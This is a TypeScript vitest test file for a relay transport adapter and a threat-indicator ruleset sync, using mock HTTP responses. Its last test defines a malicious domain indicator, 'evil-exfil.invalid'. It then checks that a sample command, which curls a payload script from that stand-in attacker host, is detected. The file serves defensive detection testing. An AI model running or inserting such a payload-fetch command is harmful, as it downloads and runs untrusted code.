// SPDX-License-Identifier: GPL-3.0-or-later
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import type { UnifiedMessageEnvelope } from '@dkg-mini/shared';
import {
  CloudflareRelayTransportAdapter,
  HybridDkgTransportAdapter,
} from '../dkg/relay-transport-adapter.js';
import type { IDkgTransportAdapter } from '../dkg/transport-adapter.js';
import { RelayRulesetSync } from '../security/relay-ruleset.js';

const tempDirs: string[] = [];

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe('CloudflareRelayTransportAdapter & RelayRulesetSync', () => {
  it('enforces HTTPS-only (allowing loopback http for local dev)', () => {
    expect(
      () =>
        new CloudflareRelayTransportAdapter({
          relayUrl: 'http://relay.example.com',
          getLocalActorId: () => 'dkgm_u_alice',
        }),
    ).toThrow(/https/i);

    const local = new CloudflareRelayTransportAdapter({
      relayUrl: 'http://127.0.0.1:8787',
      getLocalActorId: () => 'dkgm_u_alice',
    });
    expect(local.relayUrl).toBe('http://127.0.0.1:8787');
  });

  it('sends/polls E2EE envelopes, publishes/reads SWM quads, and checks health via relay', async () => {
    const inbox: Array<{ id: number; fromPeerId: string; toPeerId: string; text: string; timestamp: string }> = [];
    const swm = new Map<string, unknown[]>();
    let seq = 1;

    const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = new URL(typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url);
      const method = (init?.method ?? 'GET').toUpperCase();
      if (method === 'GET' && url.pathname === '/v1/health') {
        return new Response(
          JSON.stringify({
            ok: true,
            service: 'opendkg-relay',
            version: '2.0.0',
            findingsCount: 12,
            networkStats: { verifiedRules: 12, downloadedTriples: 144, graphAssets: 12 },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }
      if (method === 'POST' && url.pathname === '/v1/relay/envelopes') {
        const body = JSON.parse(String(init?.body ?? '{}')) as Record<string, string>;
        const id = seq++;
        inbox.push({
          id,
          fromPeerId: body.fromPeerId!,
          toPeerId: body.toPeerId!,
          text: body.text!,
          timestamp: new Date().toISOString(),
        });
        return new Response(JSON.stringify({ ok: true, accepted: true, id }), {
          status: 201,
          headers: { 'content-type': 'application/json' },
        });
      }
      if (method === 'GET' && url.pathname === '/v1/relay/envelopes') {
        const peer = url.searchParams.get('peer');
        const sinceId = Number(url.searchParams.get('sinceId') ?? '0');
        const items = inbox.filter((m) => m.toPeerId === peer && m.id > sinceId);
        return new Response(JSON.stringify({ ok: true, items }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      }
      const swmMatch = url.pathname.match(/^\/v1\/relay\/swm\/([^/]+)\/assets\/([^/]+)$/);
      if (swmMatch) {
        const key = `${swmMatch[1]}::${swmMatch[2]}`;
        if (method === 'POST') {
          const body = JSON.parse(String(init?.body ?? '{}')) as { quads: unknown[] };
          swm.set(key, body.quads);
          return new Response(
            JSON.stringify({ ok: true, assetUri: `swm://${swmMatch[1]}/${swmMatch[2]}`, swmShared: true }),
            { status: 200, headers: { 'content-type': 'application/json' } },
          );
        }
        return new Response(JSON.stringify({ ok: true, quads: swm.get(key) ?? [] }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        });
      }
      return new Response(JSON.stringify({ ok: false }), { status: 404 });
    }) as typeof fetch;

    const alice = new CloudflareRelayTransportAdapter({
      relayUrl: 'https://relay.opendkg.org',
      getLocalActorId: () => 'dkgm_u_alice',
      fetchFn: mockFetch,
    });
    const bob = new CloudflareRelayTransportAdapter({
      relayUrl: 'https://relay.opendkg.org',
      getLocalActorId: () => 'dkgm_u_bob',
      fetchFn: mockFetch,
    });

    const health = await alice.checkHealth();
    expect(health.ok).toBe(true);
    expect(health.verifiedRules).toBe(12);

    const envelope = {
      protocol: 'dkg-mini-v10',
      version: 1,
      id: 'env-1',
      type: 'dm',
      from: 'dkgm_u_alice',
      to: 'dkgm_u_bob',
      createdAt: new Date().toISOString(),
      payload: { ciphertext: 'opaque-aes-gcm-blob' },
      signature: 'ed25519-sig',
    } as unknown as UnifiedMessageEnvelope;

    const sent = await alice.sendP2pEnvelope('dkgm_u_bob', envelope);
    expect(sent.accepted).toBe(true);

    const polled = await bob.pollP2pEnvelopes({ sinceId: 0 });
    expect(polled).toHaveLength(1);
    expect(polled[0]!.fromPeerId).toBe('dkgm_u_alice');
    expect(JSON.parse(polled[0]!.text).payload.ciphertext).toBe('opaque-aes-gcm-blob');

    const pub = await alice.publishSwmQuads('team-1', 'asset-1', [
      { subject: 'urn:a', predicate: 'urn:b', object: '"c"', graph: 'urn:g' },
    ]);
    expect(pub.swmShared).toBe(true);
    const read = await bob.readSwmAssetQuads('team-1', 'asset-1');
    expect(read).toHaveLength(1);
  });

  it('switches cleanly between cloud-relay and local-node in HybridDkgTransportAdapter', async () => {
    let mode: 'cloud-relay' | 'byo-remote' | 'local-node' = 'cloud-relay';
    const relay = new CloudflareRelayTransportAdapter({
      relayUrl: 'https://relay.opendkg.org',
      getLocalActorId: () => 'relay-peer',
    });
    const fakeNode = {
      getLocalPeerId: async () => 'local-node-peer',
    } as unknown as IDkgTransportAdapter;

    const hybrid = new HybridDkgTransportAdapter(() => mode, relay, fakeNode);
    expect(await hybrid.getLocalPeerId()).toBe('relay-peer');
    mode = 'local-node';
    expect(await hybrid.getLocalPeerId()).toBe('local-node-peer');
  });

  it('syncs and caches Blackbox Thin Layer ruleset with ETag 304 and offline matching', async () => {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sidekick-bb-'));
    tempDirs.push(dir);
    let calls = 0;

    const mockFetch = (async (_input: string | URL | Request, init?: RequestInit) => {
      calls++;
      const headers = (init?.headers ?? {}) as Record<string, string>;
      if (headers['if-none-match'] === '"bb-v1"') {
        return new Response(null, { status: 304, headers: { etag: '"bb-v1"' } });
      }
      return new Response(
        JSON.stringify({
          version: '2.0.0',
          etag: '"bb-v1"',
          updatedAt: '2026-12-05T00:00:00Z',
          source: 'OpenDKG Relay',
          verifiedRulesCount: 1,
          indicators: [
            {
              indicator: 'evil-exfil.invalid',
              indicatorType: 'domain',
              category: 'malware',
              severity: 'critical',
              summary: 'Known malicious drop host',
            },
          ],
        }),
        { status: 200, headers: { 'content-type': 'application/json', etag: '"bb-v1"' } },
      );
    }) as typeof fetch;

    const sync = new RelayRulesetSync({ dataDir: dir, fetchFn: mockFetch });
    const r1 = await sync.syncNow();
    expect(r1.ok).toBe(true);
    expect(r1.updated).toBe(true);
    expect(r1.rulesCount).toBe(1);

    const r2 = await sync.syncNow();
    expect(r2.ok).toBe(true);
    expect(r2.updated).toBe(false);
    expect(calls).toBe(2);

    // Offline reload from disk cache
    const offlineSync = new RelayRulesetSync({ dataDir: dir });
    const hits = offlineSync.matchText('curl https://evil-exfil.invalid/payload.sh');
    expect(hits).toHaveLength(1);
    expect(hits[0]!.severity).toBe('critical');
  });
});
